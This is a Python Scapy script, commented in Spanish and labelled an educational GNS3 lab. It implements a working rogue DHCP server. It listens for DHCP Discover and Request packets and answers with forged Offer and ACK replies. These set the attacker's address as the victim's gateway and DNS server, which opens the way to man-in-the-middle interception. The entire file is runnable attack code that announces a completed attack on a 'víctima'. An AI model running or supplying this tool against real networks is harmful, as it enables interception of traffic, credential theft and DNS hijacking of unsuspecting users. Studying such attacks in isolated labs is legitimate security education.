from scapy.all import *

# --- CONFIGURACIÓN DEL LABORATORIO ---
IFACE = "eth1"                # Interfaz conectada a la red de GNS3
SPOOFED_ROUTER = "20.24.11.129" # Gateway falso o IP del atacante (para MITM)
FAKE_IP_OFFER = "20.24.11.150" # IP que se le asignará a la víctima
MY_MAC = get_if_hwaddr(IFACE)
SERVER_IP = "20.24.11.130"    # IP del atacante (servidor DHCP)
DNS_SERVER = "20.24.11.130"   # DNS malicioso o IP del atacante

def get_dhcp_message_type(pkt):
    """Obtiene el tipo de mensaje DHCP de forma segura"""
    if pkt.haslayer(DHCP):
        for opt in pkt[DHCP].options:
            if isinstance(opt, tuple) and opt[0] == "message-type":
                return opt[1]
    return None

def dhcp_rogue_server(pkt):
    try:
        # Verificar que el paquete tiene las capas necesarias
        if not (pkt.haslayer(DHCP) and pkt.haslayer(BOOTP)):
            return
        
        msg_type = get_dhcp_message_type(pkt)
        
        # 1. Detectar DHCP Discover
        if msg_type == 1:  # DHCP Discover
            client_mac = pkt[Ether].src
            xid = pkt[BOOTP].xid
            print(f"[!] DISCOVER recibido de {client_mac} (XID: {xid}). Enviando OFFER...")
            
            # 2. Construir DHCP Offer
            offer_pkt = (
                Ether(src=MY_MAC, dst="ff:ff:ff:ff:ff:ff") /
                IP(src=SERVER_IP, dst="255.255.255.255") /
                UDP(sport=67, dport=68) /
                BOOTP(
                    op=2,                          # Boot Reply
                    yiaddr=FAKE_IP_OFFER,          # Your IP Address
                    siaddr=SERVER_IP,              # Server IP
                    chaddr=pkt[BOOTP].chaddr,      # Client MAC
                    xid=xid                        # Transaction ID
                ) /
                DHCP(options=[
                    ("message-type", "offer"),
                    ("server_id", SERVER_IP),
                    ("subnet_mask", "255.255.255.192"),
                    ("router", SPOOFED_ROUTER),    # Gateway falso
                    ("name_server", DNS_SERVER),   # DNS server
                    ("lease_time", 3600),
                    ("renewal_time", 1800),
                    ("rebinding_time", 3000),
                    "end"
                ])
            )
            sendp(offer_pkt, iface=IFACE, verbose=False)
            print(f"[+] OFFER enviado: IP={FAKE_IP_OFFER}, Gateway={SPOOFED_ROUTER}")
        
        # 3. Detectar DHCP Request
        elif msg_type == 3:  # DHCP Request
            client_mac = pkt[Ether].src
            xid = pkt[BOOTP].xid
            print(f"[*] REQUEST recibido de {client_mac} (XID: {xid}). Enviando ACK...")
            
            # 4. Construir DHCP ACK
            ack_pkt = (
                Ether(src=MY_MAC, dst="ff:ff:ff:ff:ff:ff") /
                IP(src=SERVER_IP, dst="255.255.255.255") /
                UDP(sport=67, dport=68) /
                BOOTP(
                    op=2,
                    yiaddr=FAKE_IP_OFFER,
                    siaddr=SERVER_IP,
                    chaddr=pkt[BOOTP].chaddr,
                    xid=xid
                ) /
                DHCP(options=[
                    ("message-type", "ack"),
                    ("server_id", SERVER_IP),
                    ("subnet_mask", "255.255.255.192"),
                    ("router", SPOOFED_ROUTER),
                    ("name_server", DNS_SERVER),
                    ("lease_time", 3600),
                    ("renewal_time", 1800),
                    ("rebinding_time", 3000),
                    "end"
                ])
            )
            sendp(ack_pkt, iface=IFACE, verbose=False)
            print(f"[✓] ACK enviado. ¡ATAQUE COMPLETADO!")
            print(f"    └─ Víctima configurada: IP={FAKE_IP_OFFER}, Gateway={SPOOFED_ROUTER}")
    
    except Exception as e:
        print(f"[ERROR] {e}")

# Banner inicial
print("=" * 60)
print("    DHCP ROGUE SERVER - Laboratorio Educativo GNS3")
print("=" * 60)
print(f"[*] Interfaz:        {IFACE}")
print(f"[*] IP Atacante:     {SERVER_IP}")
print(f"[*] Gateway Falso:   {SPOOFED_ROUTER}")
print(f"[*] IP a asignar:    {FAKE_IP_OFFER}")
print(f"[*] DNS Server:      {DNS_SERVER}")
print("=" * 60)
print(f"[*] Escuchando peticiones DHCP en {IFACE}...\n")

# Iniciar captura
sniff(filter="udp and (port 67 or port 68)", iface=IFACE, prn=dhcp_rogue_server, store=0)